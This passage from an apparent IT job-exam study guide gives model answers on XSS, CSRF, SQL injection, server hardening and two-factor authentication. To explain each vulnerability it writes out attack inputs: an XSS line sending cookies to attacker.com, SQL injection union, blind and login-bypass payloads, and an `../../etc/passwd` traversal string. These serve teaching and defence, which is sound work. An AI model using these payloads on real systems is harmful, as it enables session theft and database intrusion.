   - Use a framework with automatic escaping (React, Angular escape by default).

   (b) CSRF — Cross-Site Request Forgery
   - The attacker causes a logged-in victim's browser to submit an unwanted authenticated request, performing an action the victim never intended.

   Prevention
   - CSRF token — a random unpredictable value embedded in every state-changing form and verified server-side. An off-site attacker cannot guess it.
   - SameSite cookie attribute — `Strict` or `Lax` stops the browser attaching the session cookie to cross-site requests.
   - Check the Origin and Referer headers on state-changing requests.
   - Require re-authentication or an OTP for high-value operations such as fund transfers or password changes.
   - Never use GET for actions that change state, since a GET can be triggered by an image tag.

   - Ordering note: fix XSS FIRST. While an XSS hole exists, CSRF tokens provide no protection, because injected script can read the token straight from the page.

   The two, with their defences
   ![Cross-site request forgery: a logged-in victim is made to issue a request the attacker chose](images/csrf-attack-gfg.webp)

   ***XSS** — injected script runs in the victim's browser; stopped by output encoding, CSP and `HttpOnly` cookies. **CSRF** — a forged request rides the victim's existing session; stopped by anti-CSRF tokens, `SameSite=Strict` cookies, Origin checks and re-authentication on sensitive operations. (Diagram: GeeksforGeeks, "Cross Site Request Forgery (CSRF)".)*

8. **Your bank wants to secure an e-banking online system and wants to configure a web server in your data center. What kind of tools and technology do you use for this?** *[Combined Bank Assistant Maintenance Engineer/ Assistant Engineer (IT) 24.02.2024 compact it 309 (ET: BIBM)]*

Answer: A layered set of tools and technologies is needed, organised by where each control sits.

   (a) Network perimeter
   - Next-Generation Firewall (Palo Alto, FortiGate, Cisco Firepower) with integrated IPS.
   - DMZ architecture with dual firewalls — the web server in the DMZ, the database on the internal network.
   - DDoS protection — an on-premises appliance plus an upstream scrubbing service or CDN.
   - Load balancer (F5, HAProxy, Nginx) for availability and SSL offloading.

   (b) Web and application layer
   - Web Application Firewall (F5 ASM, Imperva, ModSecurity, Cloudflare WAF) with OWASP Top 10 rule sets.
   - Reverse proxy so the real application server is never directly exposed.
   - Web server — Apache or Nginx or IIS, hardened: unnecessary modules removed, directory listing disabled, server version banner suppressed.
   - TLS 1.2/1.3 with a certificate from a trusted CA, strong cipher suites, HSTS, and TLS 1.0/1.1 and weak ciphers disabled.

   (c) Authentication and access
   - Multi-factor authentication — OTP by SMS or an authenticator app, plus device binding.
   - Strong session management — Secure, HttpOnly, SameSite cookies, short timeouts, session regeneration on login.
   - Role-based access control and least privilege.
   - Privileged Access Management with session recording for administrators.

   (d) Data protection
   - Encryption at rest — TDE for the database, encrypted backups.
   - HSM (Hardware Security Module) for key storage and PIN operations.
   - Tokenisation of card data so the application never stores the PAN.
   - Data masking in test environments.

   (e) Monitoring and detection
   - SIEM (Splunk, QRadar, Wazuh) collecting logs from every layer.
   - IDS/IPS on a mirror port.
   - EDR on all servers.
   - File Integrity Monitoring to detect unauthorised changes to web content.
   - 24/7 SOC.

   (f) Development and testing
   - Secure SDLC with code review and secure coding standards.
   - SAST and DAST tools (SonarQube, Fortify, Burp Suite, OWASP ZAP).
   - Dependency scanning for vulnerable libraries.
   - Regular VAPT by an independent third party.

   (g) Availability and continuity
   - High availability cluster, DR site in a separate seismic zone, tested backups, and defined RTO/RPO.

   (h) Compliance
   - Bangladesh Bank ICT Security Guideline, PCI DSS for card data, and ISO 27001 as the governing framework.

9. **What is SQL Injection attack? How it launched?** *[Sylhet Gas Field Limited (SGFL) Assistant Engineer (IT) 2023 compact it 588 (ET: BUET)]*

Answer: SQL injection is an attack in which malicious SQL is inserted into an application's input, causing the database to execute commands the developer never intended.

   How it is launched — the attacker's process

   Step 1 — Find an injection point
   - Test every input that reaches the database: login forms, search boxes, URL parameters, cookies, HTTP headers.
   - Enter a single quote `'`. If the application returns a database error, the input is reaching the query unescaped.

   Step 2 — Confirm the vulnerability
   - Try a boolean test: `1' AND '1'='1` (page loads normally) versus `1' AND '1'='2` (page differs). A difference confirms injection.

   Step 3 — Determine the query structure
   - Use `ORDER BY 1`, `ORDER BY 2`, ... until an error appears, revealing the number of columns.

   Step 4 — Extract data
   - Union-based: `' UNION SELECT username, password FROM users --`
   - Error-based: force errors that print table and column names.
   - Blind boolean: infer one character at a time from whether the page changes.
   - Blind time-based: `' AND IF(1=1, SLEEP(5), 0) --` and measure the delay.

   Step 5 — Escalate
   - Read system tables to map the whole schema, extract password hashes, modify or delete records, or attempt OS command execution through features such as `xp_cmdshell`.

   Automated tools
   - sqlmap performs all of the above automatically, which is why even an unskilled attacker can exploit the vulnerability.

   Prevention
   - Parameterised queries, stored procedures, whitelist validation, least-privilege database accounts, generic error messages, and a WAF.

   Launching the attack
   ![SQL injection, where injected SQL in a form field changes the meaning of the application's query](images/sql-injection-gfg.webp)

   *It is launched wherever user input reaches a query: login forms, search boxes, URL parameters, cookies and HTTP headers. The attacker first probes with a single quote to provoke a database error, then uses `UNION SELECT` to read other tables, or boolean and time-delay tests when no output is visible (**blind SQLi**). (Diagram: GeeksforGeeks, "SQL Injection".)*

10. **Write the difference types of Web application attacks?** *[Ministry of Land Assistant Maintenance Engineer 2023 compact it 595 (ET: N/A)]*

Answer: The standard reference is the OWASP Top 10. The main web application attacks:

    Injection attacks
    - SQL Injection — malicious SQL executed by the database.
    - Command Injection — OS commands executed on the server.
    - LDAP / XML / NoSQL injection — the same idea against other interpreters.

    Client-side attacks
    - Cross-Site Scripting (XSS) — script runs in another user's browser. Stored, reflected and DOM-based.
    - Cross-Site Request Forgery (CSRF) — victim's browser is made to send an unwanted authenticated request.
    - Clickjacking — an invisible frame captures the victim's clicks.

    Authentication and session attacks
    - Broken authentication — weak password policy, no lockout, predictable session IDs.
    - Session hijacking — stealing a session cookie to impersonate a user.
    - Session fixation — forcing a known session ID on the victim.
    - Credential stuffing and brute force.

    Access control attacks
    - Insecure Direct Object Reference (IDOR) — changing `id=101` to `id=102` to read another user's record.
    - Privilege escalation — a normal user gaining administrative rights.
    - Directory traversal — `../../etc/passwd` to read files outside the web root.

    Configuration and design flaws
    - Security misconfiguration — default credentials, directory listing enabled, verbose errors.
    - Sensitive data exposure — data sent or stored unencrypted.
    - Vulnerable and outdated components — an unpatched library in the dependency tree.
    - Server-Side Request Forgery (SSRF) — the server is made to fetch a URL of the attacker's choosing.
    - File upload vulnerability — uploading a web shell.

    Availability attacks
    - DoS / DDoS against the application layer, and resource exhaustion through expensive queries.

    - Common root cause across most of them: trusting input, or trusting the client. Every one of these is prevented by validating on the server and never assuming the request came from your own page.

11. **Write two differences between SQL Injection and cross site scripting (XSS).** *[BICIC Assistant Programmer 2022 compact it 630 (ET: BUET)]*

Answer: Two key differences:

    1. Target and execution location
    - SQL injection targets the SERVER's database. The malicious code executes on the server, inside the database engine.
    - XSS targets ANOTHER USER's browser. The malicious code executes on the client side, in the victim's browser.

    2. Language injected and what is compromised
    - SQL injection injects SQL, and compromises the DATA — the attacker can read, modify or delete the entire database.
    - XSS injects JavaScript or HTML, and compromises the USER — the attacker steals session cookies, credentials and acts as that user.

    Fuller comparison

    | Point | SQL Injection | XSS |
    |---|---|---|
    | Injected language | SQL | JavaScript / HTML |
    | Executes on | Server (database) | Client (victim's browser) |
    | Victim | The application and its data | Another user of the application |
    | Data at risk | Entire database | Session cookies, user data on the page |
    | Main prevention | Parameterised queries | Output encoding and CSP |
    | Severity | Usually critical — total data loss | High — account takeover |

    - Shared root cause: both arise from untrusted input being interpreted as code rather than data. The fix in both cases is to keep data and code strictly separate — parameterisation for SQL, encoding for HTML.

   Two clear differences
   ![An SQL injection attack passing crafted SQL into the application's database query](images/sql-injection-gfg.webp)

   ***Target** — SQLi attacks the database on the server; XSS attacks other users' browsers. **Payload** — SQLi injects SQL, XSS injects JavaScript. And the fixes differ accordingly: parameterised queries for one, output encoding for the other. (Diagram: GeeksforGeeks, "SQL Injection".)*

12. **What is SQL injection? How to prevent it?** *[SPCB Sub-Assistant Programmer 2022 compact it 738 (ET: N/A)]*

Answer: SQL injection is a vulnerability where an attacker inserts malicious SQL through a user input field, causing the database to run unintended commands. It occurs whenever user input is concatenated directly into a SQL query.

    Example
    ```sql
    -- Vulnerable login query
    SELECT * FROM users WHERE username='$user' AND password='$pass'

    -- Attacker enters username:  admin' --
    SELECT * FROM users WHERE username='admin' --' AND password=''
    ```
    - The `--` comments out the password check, so the attacker logs in as admin without a password.

    Prevention
    - Prepared statements with bound parameters — the definitive fix. Query structure is fixed before input arrives, so input can never alter it.
    - Stored procedures using parameters.
    - Whitelist input validation — accept only the expected type, length and characters.
    - Least-privilege database account — no DROP, no administrative rights, and only the tables the application needs.
    - Escape input only where parameterisation is impossible, using the driver's own escape function.
    - Generic error messages so database internals are never disclosed.
    - ORM frameworks that parameterise automatically.
    - Web Application Firewall and regular penetration testing as additional layers.

    - The order matters: parameterised queries first, everything else as defence in depth. Validation and WAF alone are not sufficient, because attackers routinely bypass filters.

   The mechanism and the cure
   ![An SQL injection attack through a vulnerable web form](images/sql-injection-gfg.webp)

   *SQL injection inserts SQL into an input field so that it executes as part of the query. Prevented by **parameterised queries**, input validation, least-privilege accounts, suppressed error details and a WAF. (Diagram: GeeksforGeeks, "SQL Injection".)*

13. **What is Cross site script XSS and how can fix it?** *[SPCB Sub-Assistant Programmer 2022 compact it 738 (ET: N/A)]*

Answer: XSS is a vulnerability that lets an attacker inject malicious script into a web page, which then executes in the browsers of other users who view that page, running with those users' privileges and session.

    Types
    - Stored (persistent) — the script is saved on the server, in a comment, profile or forum post, and served to every visitor. Most dangerous.
    - Reflected (non-persistent) — the script is included in a crafted URL and echoed back in the response. The victim must click the link.
    - DOM-based — client-side JavaScript inserts untrusted data into the DOM without sanitising it; the server never sees the payload.

    Example
    ```html
    <script>fetch('http://attacker.com/?c=' + document.cookie)</script>
    ```
    - Posted as a comment, this sends every reader's session cookie to the attacker.

    How to fix it

    1. Output encoding — the primary fix
    - Encode all untrusted data for the context in which it appears. In HTML, `<` becomes `&lt;` and `>` becomes `&gt;`, so the browser DISPLAYS the text instead of executing it.
    - Different contexts need different encoding: HTML body, HTML attribute, JavaScript, CSS and URL each have their own rules.

    2. Input validation and sanitisation
    - Whitelist what is allowed. For rich text, use a maintained sanitiser such as DOMPurify — never write your own filter.

    3. Content Security Policy (CSP)
    - An HTTP header telling the browser to execute scripts only from approved sources, which blocks injected inline script even if it gets through.

    4. HttpOnly and Secure cookies
    - `HttpOnly` prevents JavaScript from reading the session cookie, so even a successful XSS cannot steal the session.

    5. Safe DOM APIs
    - Use `textContent` instead of `innerHTML`; avoid `eval()` and `document.write()`.

    6. Use a framework with automatic escaping
    - React, Angular and Vue escape output by default. Disabling that (`dangerouslySetInnerHTML`) is where XSS usually re-enters.

    - Golden rule: never trust input, always encode output — and encode according to where the data will actually be placed.

   How the script gets in
   ![A cross-site scripting attack: the injected script is stored on the server and executed in other users' browsers](images/xss-attack-gfg.webp)

   *XSS puts the attacker's JavaScript into a page that other users load, so it runs **with their session**. Fixing it: **encode output** for the context it goes into (HTML body, attribute, JavaScript, URL — each needs a different encoding), validate input by whitelist, mark session cookies `HttpOnly` and `Secure`, apply a **Content Security Policy**, and use a templating engine that escapes by default. (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

14. **Write down the counter measure of SQL injection attack.** *[BDCCL Assistant Manager (Cyber Security) 14.10.2022 compact it 753 (ET: N/A)]*

Answer: Countermeasures in order of effectiveness.

    1. Parameterised queries / prepared statements — the primary countermeasure
    ```java
    PreparedStatement ps = conn.prepareStatement(
        "SELECT * FROM accounts WHERE acc_no = ? AND pin = ?");
    ps.setString(1, accNo);
    ps.setString(2, pin);
    ```
    - The query structure is compiled before the data arrives, so input can never change its meaning. This eliminates the vulnerability rather than filtering it.

    2. Stored procedures
    - Predefined queries with parameters, provided the procedure itself does not build dynamic SQL internally.

    3. Input validation (whitelisting)
    - Enforce expected data type, length, format and character set. Reject invalid input rather than trying to clean it.

    4. Principle of least privilege
    - The application's database account should have only SELECT, INSERT and UPDATE on the tables it needs — never DROP, never DBA rights. This limits the damage even if injection succeeds.

    5. Escaping special characters
    - Only where parameterisation is genuinely impossible, using the database driver's own escaping function.

    6. Error handling
    - Show generic messages to users; log full details server-side. Detailed SQL errors are a roadmap for the attacker.

    7. Web Application Firewall
    - Blocks known injection patterns. A useful layer, but not a substitute for fixing the code.

    8. Use an ORM
    - Hibernate, Entity Framework and Django ORM generate parameterised queries by default.

    9. Regular testing
    - Automated scanning (sqlmap, OWASP ZAP), manual penetration testing, and code review focused on how queries are constructed.

    10. Keep the database and drivers patched, disable dangerous features such as `xp_cmdshell`, and monitor query logs for anomalies.

   The countermeasures
   ![SQL injection: untrusted input concatenated into a query lets the attacker read or change the database](images/sql-injection-gfg.webp)

   *Countermeasures worth listing: prepared statements, ORM with bound parameters, whitelist validation, escaping as a last resort only, least-privilege database users, disabling detailed SQL errors, WAF rules, and periodic penetration testing and code review. (Diagram: GeeksforGeeks, "SQL Injection".)*

15. **What is SQL Injection? How can we protect web Application from SQL Injection attack?** *[SPCBL Assistant Maintenance Engineer 20.11.2021 compact it 874 (ET: N/A)]*

Answer: SQL injection is a web application vulnerability in which an attacker submits crafted input containing SQL syntax, which the application concatenates into a query, causing the database to execute the attacker's commands.

    What an attacker can achieve
    - Bypass login without a password, read the entire database including password hashes, modify or delete records, escalate privileges, and in poorly configured systems execute operating system commands.

    How to protect a web application

    (a) Code level — the real fix
    - Use prepared statements with bound parameters everywhere. There should be no string concatenation of user input into SQL anywhere in the codebase.
    - Use stored procedures with parameters.
    - Use an ORM that parameterises by default.
    - Apply whitelist input validation on type, length and format.

    (b) Database level
    - Least privilege for the application account — no DDL rights, no administrative rights.
    - Separate accounts for read and write operations.
    - Disable dangerous stored procedures such as `xp_cmdshell`.
    - Keep the database engine patched.

    (c) Application configuration
    - Generic error pages — never expose SQL errors or stack traces.
    - Disable verbose debugging in production.
    - Encrypt sensitive columns so stolen data is less useful.

    (d) Perimeter and monitoring
    - Web Application Firewall with injection rule sets.
    - Database activity monitoring to alert on unusual query patterns.
    - Centralised logging into a SIEM.

    (e) Process
    - Secure coding standards and mandatory code review.
    - SAST and DAST in the build pipeline.
    - Regular independent VAPT.
    - Developer training — this vulnerability persists because developers keep writing concatenated queries.

    - Summary: SQL injection is completely preventable at the code level. Every other control is damage limitation for the cases the code missed.

   Protecting the application
   ![An SQL injection attack reaching the database through a web application's query](images/sql-injection-gfg.webp)

   *Protection is layered: the **code** uses prepared statements; the **database account** has only the rights it needs; the **errors** reveal nothing; the **WAF** blocks known patterns; and the **tests** look for it on every release. Only the first is a real fix — the rest reduce the damage if the first is forgotten somewhere. (Diagram: GeeksforGeeks, "SQL Injection".)*

16. **What is SQL injection? How many ways to prevent it?** *[Bangladesh Television Assistant Programmer 2019 compact it 1064 (ET: N/A)]*

Answer: SQL injection is a code injection attack in which malicious SQL statements are inserted into an application's input fields and then executed by the backend database, allowing unauthorised access to or manipulation of data.

    Ways to prevent it — eight main methods

    1. Prepared statements (parameterised queries) — the most effective. The SQL structure is fixed before user data is bound, so input can never be interpreted as code.

    2. Stored procedures — predefined queries taking parameters, provided no dynamic SQL is built inside them.

    3. Input validation (whitelisting) — accept only the expected data type, length, format and character set; reject everything else.

    4. Escaping user input — using the database driver's own escape function, for the rare case where parameterisation is impossible.

    5. Least privilege — the application's database account should hold only the minimum rights, never DROP or DBA privileges.

    6. Proper error handling — generic messages to the user, full details logged server-side only.

    7. ORM frameworks — Hibernate, Entity Framework, Django ORM and similar generate parameterised SQL automatically.

    8. Web Application Firewall and regular testing — a WAF blocks known injection patterns, and VAPT plus automated scanning finds what code review missed.

    - Additional supporting measures: keep the database patched, disable dangerous features such as `xp_cmdshell`, encrypt sensitive columns, and monitor database activity for anomalous queries.
    - The essential point: methods 1 and 2 eliminate the vulnerability; the rest reduce the damage if it slips through.

   Ways to prevent it
   ![SQL injection through a vulnerable input field](images/sql-injection-gfg.webp)

   *Six ways, from strongest down: parameterised queries, stored procedures written safely, whitelist input validation, escaping special characters, least-privilege accounts, and a web application firewall. (Diagram: GeeksforGeeks, "SQL Injection".)*

17. **(খ) Cross Site Scripting (XSS) বলতে কী বোঝায়? এর হাত থেকে রক্ষা পাওয়ার পদ্ধতিগুলো লিখুন।** *[16th NTRCA Lecturer (ICT) (ICT): 2019 compact it 1090 (ET: N/A)]*

Answer:

    (a) What XSS means
    - Cross-Site Scripting is a web vulnerability in which an attacker injects malicious script (usually JavaScript) into a web page. When another user loads that page, the script executes in THEIR browser, with their session and their privileges.
    - The application is the delivery vehicle; the victim is another user of the site.

    Types
    - Stored XSS — the payload is saved on the server and served to everyone who views the page.
    - Reflected XSS — the payload is in a crafted URL and echoed back in the response.
    - DOM-based XSS — client-side JavaScript writes untrusted data into the page.

    What an attacker gains
    - Session cookie theft leading to account takeover, keylogging, defacement, redirecting users to phishing sites, and performing actions as the victim.

    (b) Protection methods

    - Output encoding — the primary defence. Encode every piece of untrusted data before rendering it, according to its context (HTML body, attribute, JavaScript, URL). `<script>` becomes `&lt;script&gt;` and is displayed rather than executed.
    - Input validation and sanitisation — whitelist acceptable input; for rich text use a maintained sanitiser such as DOMPurify rather than a hand-written filter.
    - Content Security Policy (CSP) — an HTTP header restricting which script sources the browser may execute, which neutralises injected inline script.
    - HttpOnly cookie flag — JavaScript cannot read the session cookie, so even successful XSS cannot steal the session.
    - Secure and SameSite cookie flags for additional protection.
    - Avoid dangerous DOM APIs — use `textContent` instead of `innerHTML`; never use `eval()`.
    - Use a framework with automatic escaping — React, Angular and Vue escape by default.
    - X-XSS-Protection and X-Content-Type-Options headers as legacy browser hardening.
    - Regular security testing — SAST, DAST and penetration testing.
    - Developer training on the rule: never trust input, always encode output.

   XSS কীভাবে কাজ করে
   ![Cross-site scripting: the attacker's script is stored and then executed in other users' browsers](images/xss-attack-gfg.webp)

   ***Cross Site Scripting (XSS)** হলো এমন আক্রমণ যেখানে আক্রমণকারী ওয়েবপেজে দূষিত JavaScript ঢুকিয়ে দেয়, এবং সেটি অন্য ব্যবহারকারীর ব্রাউজারে তাঁরই অধিকারে চলে — ফলে session cookie চুরি, পেজ বিকৃতি বা ভুয়া ফর্ম দেখানো সম্ভব হয়। রক্ষা পাওয়ার উপায় — **output encoding**, whitelist ভিত্তিক input validation, `HttpOnly` cookie, **Content Security Policy**, এবং স্বয়ংক্রিয়ভাবে escape করে এমন template engine ব্যবহার। (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

18. **What is session hijacking and how to encrypt username and password in PHP?** *[Bangladesh Bank Assistant Maintenance Engineer 2017 compact it 1227-1228 (ET: N/A)]*

Answer:

    (a) Session hijacking
    - An attack in which the attacker takes over an already authenticated session by stealing or predicting the session identifier. No password is needed — possessing the session token IS being the user, as far as the server is concerned.

    How the session ID is obtained
    - Packet sniffing on an unencrypted connection.
    - XSS reading `document.cookie`.
    - Session fixation — forcing a known session ID on the victim before they log in.
    - Predictable session IDs generated by a weak algorithm.
    - Man-in-the-middle interception.

    Prevention
    - HTTPS everywhere, so the cookie can never be sniffed.
    - HttpOnly, Secure and SameSite cookie flags.
    - Regenerate the session ID on login (`session_regenerate_id(true)`), which defeats session fixation.
    - Long, cryptographically random session IDs.
    - Short idle timeouts and re-authentication for sensitive actions.
    - Optionally bind the session to the client IP or user agent.

    (b) Handling username and password in PHP

    Passwords must be HASHED, not encrypted. Encryption is reversible; if the database is stolen along with the key, every password is exposed. Hashing is one-way.

    ```php
    // Registration — hash the password
    $hash = password_hash($password, PASSWORD_DEFAULT);
    // PASSWORD_DEFAULT currently uses bcrypt, and includes a random salt automatically

    // Store $hash in the database (60+ characters)

    // Login — verify
    if (password_verify($enteredPassword, $storedHash)) {
        session_regenerate_id(true);
        $_SESSION['user'] = $username;
        // login successful
    }
    ```

    Why `password_hash()` and not `md5()` or `sha1()`
    - MD5 and SHA-1 are fast, which makes brute-forcing billions of guesses per second feasible on a GPU. They are also broken for collision resistance.
    - `password_hash()` uses bcrypt (or Argon2), which is deliberately SLOW and includes a random salt per password, so identical passwords produce different hashes and rainbow tables are useless.

    Protecting the credentials in transit
    - Always use HTTPS/TLS. Encrypting the password in JavaScript before sending is not a substitute — an attacker who can read the traffic can also read or replace the script.

19. **What are the important steps to secure a web server?** *[Bangladesh Bank Assistant Maintenance Engineer 2017 compact it 1228 (ET: N/A)]*

Answer:

    (a) Operating system hardening
    - Install only what is needed; remove unnecessary packages and services.
    - Apply security patches promptly — unpatched servers are the most common breach cause.
    - Disable unused ports and protocols.
    - Rename or disable default accounts; remove guest accounts.
    - Enforce a strong password policy and use SSH keys rather than passwords.

    (b) Web server configuration
    - Run the web server as a non-privileged user, never as root or Administrator.
    - Disable directory listing and remove default sample pages and applications.
    - Hide the version banner (`ServerTokens Prod`, `ServerSignature Off`), so version-specific exploits cannot be targeted easily.
    - Disable unnecessary modules and HTTP methods (TRACE, PUT, DELETE).
    - Set correct file and directory permissions; the web root should not be writable by the web server process.
    - Configure security headers: HSTS, CSP, X-Frame-Options, X-Content-Type-Options.

    (c) Encryption
    - TLS 1.2/1.3 only, with a certificate from a trusted CA.
    - Disable SSLv3, TLS 1.0 and 1.1, and weak ciphers.
    - Redirect all HTTP to HTTPS, and enable HSTS.

    (d) Network protection
    - Place the server in a DMZ, never on the internal LAN.
    - Firewall allowing only ports 80 and 443 inbound.
    - WAF in front of the application.
    - DDoS protection and rate limiting.
    - Restrict administrative access to a management VLAN or through a VPN and bastion host.

    (e) Application security
    - Secure coding practices, input validation, parameterised queries, output encoding.
    - Regular VAPT and dependency scanning for vulnerable libraries.
    - Remove test files, backup files and source control directories (`.git`) from the web root.

    (f) Access control
    - Least privilege, role-based access, MFA for administrative logins, and disabling of unused accounts.

    (g) Monitoring, logging and backup
    - Centralised logging to a SIEM, File Integrity Monitoring on web content, IDS/IPS, and alerting.
    - Regular backups stored off-server, with tested restores.
    - Documented incident response plan.

    (h) Physical and operational
    - Secure data centre access, redundant power and cooling, and change management for every configuration change.

    - Underlying principle: defence in depth plus default deny — remove everything not needed, permit only what is required, and monitor everything that remains.


20. **What is Cross site scripting? Reflected XSS & stored XSS in terms of how the payload is delivered to the victim.** *[RAKUB Assistant Network Engineer 05-06-2026]*

    Answer: Cross-Site Scripting (XSS) is a client-side code injection vulnerability where an attacker injects malicious scripts (usually JavaScript) into a trusted website, which then executes inside a victim's web browser.

    - Reflected XSS vs Stored XSS (Payload Delivery):

      Reflected XSS (Non-Persistent):
      - Payload Delivery: The malicious script is not stored on the server. Instead, it is delivered to the victim via a crafted URL link, email, or phishing message containing the payload in a query parameter.
      - Execution: When the victim clicks the link, the server reads the input from the HTTP request and reflects it immediately in the HTTP response page without proper sanitization. The victim's browser executes the script.
      - Scope: Affects only the individual victim who clicks the specifically crafted link.

      Stored XSS (Persistent):
      - Payload Delivery: The malicious script is permanently stored in the target application's database or server storage (e.g., in a comment box, user profile field, forum post, or message board).
      - Execution: When any victim visits the affected page, the server retrieves the stored script from the database and embeds it into the HTML page sent to the victim, executing automatically in their browser.
      - Scope: Affects any user who views the page containing the stored content, making it far more dangerous and widespread.

    - Primary Impact: Session hijacking via `document.cookie` theft, unauthorized actions, phishing form injection, and keystroke logging.
    - Prevention: Context-aware output encoding (HTML, JavaScript, URL encoding), strict input validation, and implementing a strong Content Security Policy (CSP).

   Where the payload is stored
   ![Stored cross-site scripting, where the malicious script is saved by the server and served to every visitor who views the page](images/xss-attack-gfg.webp)

   ***Stored (persistent) XSS** — the script is saved in the database (a comment, a profile field) and runs for **every** user who opens that page; the most dangerous kind. **Reflected XSS** — the script travels in the request itself, usually a crafted URL, and is echoed straight back in the response, so it only affects the one victim who clicks the link. A third kind, **DOM-based XSS**, never reaches the server at all: client-side JavaScript writes the untrusted value into the page. (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

21. **A login page constructs SQL queries by directly concatenating user-supplied usernames and passwords into SQL statements. Identify and explain the potential security vulnerability, demonstrate with an example how it can be exploited to bypass authentication, and recommend measures to prevent the vulnerability and store passwords securely.** *[Combined bank Assistant Programmer / Senior Officer (Assistant Programmer) 31-10-2026]*

   Answer: Directly joining user input into a SQL query creates a **SQL Injection (SQLi)** vulnerability. It lets an attacker change the meaning of the SQL command and bypass login checks or steal database data.

   ![Flow showing how malicious user input alters a database query in a SQL injection attack](images/sql-injection-gfg.webp)

   *How SQL injection alters the intended database query. (Diagram: GeeksforGeeks, "SQL Injection".)*

   1 — Identifying and Explaining the Vulnerability
   When an app builds a query using string concatenation, the database cannot tell the difference between the programmer's SQL code and the user's input. If the user types SQL characters like `'`, `--`, or `OR`, those characters become part of the executed SQL command.

   2 — Authentication Bypass Example
   Suppose the backend builds this query:
   ```sql
   SELECT * FROM users
   WHERE username = '$user' AND password = '$pass';
   ```
   If an attacker enters `' OR '1'='1` as the username (or `admin' --` to comment out the password check), the query becomes:
   ```sql
   SELECT * FROM users
   WHERE username = 'admin' --' AND password = '';
   ```
   Because `--` turns the rest of the line into a comment, the database ignores the password check and logs the attacker in as `admin`.

   3 — How to Prevent SQL Injection
   - **Parameterized Queries (Prepared Statements):** Always use placeholders (`?` or `:name`). The database treats user input strictly as data, never as SQL code.
   - **Input Validation & Least Privilege:** Validate input formats (e.g., length, allowed characters) and give the web app's database account only the minimum permissions it needs (never `DROP` or admin rights).

   4 — How to Store Passwords Securely
   - **Never store plain-text or encrypted passwords:** Encryption is two-way; if the key leaks, all passwords leak.
   - **Use Salted Slow Hashing:** Hash passwords with a strong, slow algorithm such as **Argon2** or **bcrypt** (or `PBKDF2`). Always add a unique random `salt` to each password before hashing so identical passwords produce different hashes and resist rainbow-table attacks.

## Authentication & Access Control (17)


### Two-Factor / Multi-Factor Authentication (8)

1. **Multi-Factor Authentication (MFA) is mandatory in modern banking infrastructure. (a) Define the concept of MFA and explicitly list the three globally recognized categories of authentication factors.** *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)]*

Answer:

   (a) Definition of MFA
   - Multi-Factor Authentication requires a user to present two or more independent credentials from DIFFERENT categories before access is granted.
   - The point is independence: compromising one factor must not compromise the other. Two passwords are not MFA, because both come from the same category.

   (b) The three globally recognised categories

   1. Something you KNOW (knowledge factor)
   - Password, PIN, security question answer, passphrase.
   - Weakness: can be guessed, phished, shoulder-surfed or reused across sites.

   2. Something you HAVE (possession factor)
   - Mobile phone receiving an OTP, hardware token, smart card, security key (YubiKey), authenticator app generating a TOTP.
   - Weakness: can be lost, stolen, or in the case of SMS, intercepted by SIM swap.

   3. Something you ARE (inherence factor)
   - Fingerprint, face recognition, iris scan, voice pattern, retina scan.
   - Weakness: cannot be changed if compromised, and can produce false accept/reject errors.

   Two further factors sometimes listed
   - Somewhere you are (location) — GPS or IP geolocation, used for risk-based authentication.
   - Something you do (behaviour) — typing rhythm, gait, signature dynamics.

   Why MFA is mandatory in banking
   - Passwords alone fail constantly through phishing, reuse and breach. MFA means a stolen password is not sufficient to take over an account.
   - Bangladesh Bank's ICT Security Guideline and PCI DSS both require it for administrative and remote access.
   - Typical banking implementation: password (know) + OTP to registered mobile (have), with fingerprint (are) for app login.

2. **টু-ফ্যাক্টর অথেনটিকেশন এবং ডিজিটাল সিগনেচার দিয়ে ডেটার সুরক্ষা কীভাবে করা হয়?** *[Assistant Programmer - Department of Immigration & Passports 15.07.2026 compact it 1464 (ET: N/A)]*

Answer:

   (a) How Two-Factor Authentication protects data
   - It protects ACCESS to data by requiring two independent proofs of identity from different categories.
   - Even if an attacker steals the password through phishing or a breach, they still lack the second factor — the physical phone or the fingerprint — so they cannot log in.
   - It defeats the most common attack chain entirely: credential theft followed by account takeover.
   - In banking it also protects individual TRANSACTIONS, since an OTP is required per transfer, not just at login.

   Example
   - A customer logs in with a password (something they know), then enters an OTP sent to their registered mobile (something they have). A stolen password alone achieves nothing.

   (b) How Digital Signature protects data
   - It protects the DATA ITSELF, providing three guarantees:
   - Integrity — the document hash is signed, so any alteration, even a single character, breaks the verification.
   - Authentication — only the holder of the private key could have produced the signature, proving who sent it.
   - Non-repudiation — the signer cannot later deny signing, because nobody else holds that private key.

   How it works
   - Sign: `Signature = Encrypt(Hash(document), sender's private key)`
   - Verify: decrypt the signature with the sender's public key, independently hash the received document, and compare.

   (c) How they complement each other
   - 2FA answers "who is accessing?" — it controls entry.
   - Digital signature answers "is this data genuine and unaltered?" — it protects the content and its origin.
   - A secure system needs both: 2FA stops an impostor logging in, and a digital signature ensures that even an authorised user's instructions cannot be tampered with in transit or later denied.

3. **(a) What is 2-factor authentication? Describe it with an example.** *[BPSC (Ministry of Power, Energy & Mineral Resources) Assistant Director (ICT) (CS/CSE) 29.05.2025 compact it 1356 (ET: N/A)], [BPSC Workshop Maintenance Engineer (CSE) 2021 compact it 796 (ET: N/A)]*

Answer: Two-Factor Authentication (2FA) is a security process requiring exactly two DIFFERENT categories of credential before access is granted. It is the most common form of multi-factor authentication.

   The three factor categories, of which 2FA uses two
   - Something you know — password, PIN.
   - Something you have — mobile phone, hardware token, smart card.
   - Something you are — fingerprint, face, iris.

   Critical rule
   - The two factors must come from DIFFERENT categories. A password plus a security question is NOT 2FA — both are knowledge factors, and both can be phished in a single conversation.

   Example — online banking transfer
   - Step 1 — the customer enters their username and password on the bank's website. *(Factor 1: something you know)*
   - Step 2 — the bank sends a 6-digit OTP to the customer's registered mobile number.
   - Step 3 — the customer enters that OTP. *(Factor 2: something you have — the phone)*
   - Step 4 — only after both succeed is the transfer executed.

   Why this is effective
   - An attacker who has phished the password still cannot log in, because they do not have the customer's physical phone.
   - Conversely, someone who steals the phone still needs the password.

   Other common implementations
   - Gmail: password + Google Authenticator TOTP code.
   - ATM: card (have) + PIN (know) — the oldest widely deployed 2FA.
   - Corporate VPN: password + hardware token.
   - Mobile banking app: PIN + fingerprint.

   Weaknesses to note
   - SMS-based OTP is the weakest form — vulnerable to SIM swap fraud and SS7 interception. An authenticator app or hardware security key is considerably stronger.

